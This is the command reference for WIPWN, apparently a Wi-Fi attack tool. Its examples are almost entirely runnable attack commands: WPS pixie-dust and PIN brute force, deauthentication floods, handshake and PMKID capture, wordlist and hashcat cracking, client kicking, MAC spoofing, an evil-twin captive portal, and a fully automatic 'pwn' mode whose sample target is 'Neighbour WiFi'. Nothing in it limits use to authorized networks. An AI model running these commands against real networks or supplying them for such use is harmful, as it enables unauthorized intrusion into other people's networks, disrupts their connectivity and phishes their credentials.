# WIPWN 4.0.0 — command reference

Run `wipwn.py` with no arguments for the colored interactive menu.
Every subcommand also has `--help`, and the top-level help is a colored panel.

## One-line mode (OneShot style)

No subcommand needed — flags work straight after the script name:

```bash
sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K

sudo python3 wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF \
     --online-bruteforce --bruteforce-threads 8 --pin-limit 5000

sudo python3 wipwn.py -i wlan0 --scan
```

| Flag | Meaning |
|---|---|
| `-i, --interface IFACE` | wireless interface (default `wlan0`) |
| `-b, --bssid AA:BB:CC:DD:EE:FF` | target AP |
| `-p, --pin PIN` | try one specific PIN |
| `-N, --null-pin` | null PIN (00000000) |
| `-K, --pixie-dust` | pixie dust attack |
| `-B, --online-bruteforce` | online PIN bruteforce (resumable) |
| `--pin-limit N` | stop after N PIN attempts (0 = unlimited) |
| `--bruteforce-threads N` | worker threads for PIN candidate generation (default 4) |
| `--scan, --scan-only` | list WPS networks only |
| `-k / -r` | kill interfering processes / restore them |
| `-w / -l / -c` | write creds / loop / clear screen |
| `-d / -t` | delay between PINs / wait after WPS lock |
| `-F / -S` | pixiewps --force / show pixiewps command |
| `-v` | verbose |

Every OneShot option (`-P`, `--pixie-dust`, `--pbc`, `-F`, `-S`, `-I`, `-M`, `-D`,
`--reverse-scan`, `--vuln-list`) is accepted in one-line mode too, so old OneShot
command lines keep working — just swap `python3 ose.py` for `python3 wipwn.py`.

## Setup / diagnostics

```bash
wipwn.py check                       # tools, interfaces, monitor support
wipwn.py doctor                      # same + platform / loot / gaps
wipwn.py install --core              # python + iw + wpa_supplicant + tsu
wipwn.py install --wps               # + aircrack-ng, reaver, pixiewps
wipwn.py install --full              # everything (hashcat, hcxdumptool, ...)
wipwn.py install --full --dry-run    # print the commands only
wipwn.py selftest                    # crypto + parser + pcap self test
```

## Monitor mode

```bash
wipwn.py mon up -i wlan0
wipwn.py mon status -i wlan0
wipwn.py mon down -i wlan0
```

## Scan

```bash
wipwn.py scan -s 30                  # 30s scan, store in loot
wipwn.py scan -i wlan0 -s 20 -c 6
wipwn.py scan --filter tp-link
```

## Capture

```bash
wipwn.py handshake aa:bb:cc:dd:ee:ff -c 6 -s 60
wipwn.py handshake aa:bb:cc:dd:ee:ff -c 6 --client 11:22:33:44:55:66
wipwn.py handshake aa:bb:cc:dd:ee:ff --no-deauth
wipwn.py pmkid aa:bb:cc:dd:ee:ff -c 6 -s 45
wipwn.py sae aa:bb:cc:dd:ee:ff -c 36
```

## Deauth

```bash
wipwn.py deauth aa:bb:cc:dd:ee:ff                  # one burst (8 frames)
wipwn.py deauth aa:bb:cc:dd:ee:ff -n 32 -c 6
wipwn.py deauth aa:bb:cc:dd:ee:ff --client 11:22:33:44:55:66
wipwn.py deauth aa:bb:cc:dd:ee:ff --continuous --rounds 50 --delay 0.2
```

## Hidden SSIDs / probe sniffing

```bash
wipwn.py hidden -i wlan0 -s 40        # hop 2.4 + 5 GHz channels
wipwn.py hidden -i wlan0 -c 6 -s 30 --no-hop
```

Output:
- **hidden SSID(s) revealed** — BSSID → SSID pairs learned from probe responses
- **probe requests** — client MAC → SSIDs it has been looking for

## WPS

### wpa_supplicant engine (no monitor mode, no reaver)

```bash
wipwn.py -i wlan0 --scan                    # WPS networks only
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -K   # pixie dust
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B   # online PIN bruteforce (resumes)
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -N   # null PIN
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF --pbc
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -p 12345670
wipwn.py -i wlan0 -k                       # kill interfering processes
wipwn.py -i wlan0 -r                       # restore them
```

Bruteforce knobs:

```bash
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B --bruteforce-threads 8 --pin-limit 5000
wipwn.py -i wlan0 -b AA:BB:CC:DD:EE:FF -B --pin-limit 200 -d 0.5
```

The same flags also work under the old subcommand form (`wipwn.py ose ...`), which
is kept for scripts.

### reaver / pixiewps path (needs monitor mode)

```bash
wipwn.py wps scan
wipwn.py wps pixie aa:bb:cc:dd:ee:ff -c 6
wipwn.py wps pin   aa:bb:cc:dd:ee:ff -c 6
wipwn.py wps brute aa:bb:cc:dd:ee:ff -c 6 -s 60
wipwn.py wps pins  aa:bb:cc:dd:ee:ff    # offline PIN candidates from BSSID
```

## Cracking

```bash
wipwn.py crack --rules -w rockyou.txt
wipwn.py crack -w wordlists/wifi-common.txt
wipwn.py crack --mask "?u?l?l?l?d?d?d?d"
wipwn.py crack --numeric --min-len 8 --max-len 10
wipwn.py crack --external -w rockyou.txt     # try hashcat first
wipwn.py crack path/to/capture.pcap
wipwn.py crack path/to/hash.22000
```

## Smart wordlist

```bash
wipwn.py wordlist --ssid "TP-Link_2F4A"
wipwn.py wordlist --ssid "Airtel_Home" --bssid 00:11:22:33:44:55
wipwn.py wordlist --all -o ~/wl.txt
wipwn.py wordlist --ssid "MyWiFi" --crack     # generate + crack in one shot
```

## Hashcat

```bash
wipwn.py hashcat -w rockyou.txt
wipwn.py hashcat -w rockyou.txt --rules
wipwn.py hashcat --mask "?u?l?l?l?d?d?d?d"
wipwn.py hashcat capture.22000 -w rockyou.txt
```

## Connect / QR

```bash
wipwn.py connect --last
wipwn.py connect --ssid "MyWiFi" --psk "password123" -i wlan0
wipwn.py qr --last
wipwn.py qr --ssid "MyWiFi" --psk "password123"
```

## Evil twin

```bash
wipwn.py eviltwin "MyWiFi" -c 6 -i wlan0
```

Writes the kit (hostapd.conf, dnsmasq.conf, captive portal) into `~/.wipwn/`.

## Info / reports / loot

```bash
wipwn.py loot
wipwn.py loot report
wipwn.py loot export
wipwn.py loot clear
wipwn.py report
wipwn.py report -o /sdcard/wipwn-report.html
wipwn.py vendor --scan
wipwn.py vendor aa:bb:cc:dd:ee:ff
wipwn.py vendor aa:bb:cc:dd:ee:ff --offline
wipwn.py clients -i wlan0
wipwn.py clients -i wlan0 --kick --bssid aa:bb:cc:dd:ee:ff
wipwn.py mac -i wlan0 --random
wipwn.py mac -i wlan0 --set 02:11:22:33:44:55
```

## BEAST MODE (full auto)

```bash
wipwn.py pwn --target aa:bb:cc:dd:ee:ff
wipwn.py pwn --target "Neighbour WiFi"
wipwn.py pwn --target aa:bb:cc:dd:ee:ff --no-connect
```

Phases:

1. scan (30 s) and pick the target
2. WPS pixie-dust if the AP advertises WPS
3. PMKID capture
4. WPA2 handshake capture (deauth + sniff)
5. crack with a generated smart wordlist + built-in list, then connect

## Exit codes

`0` success · `1` failure / nothing found · `2` no root · `130` Ctrl-C
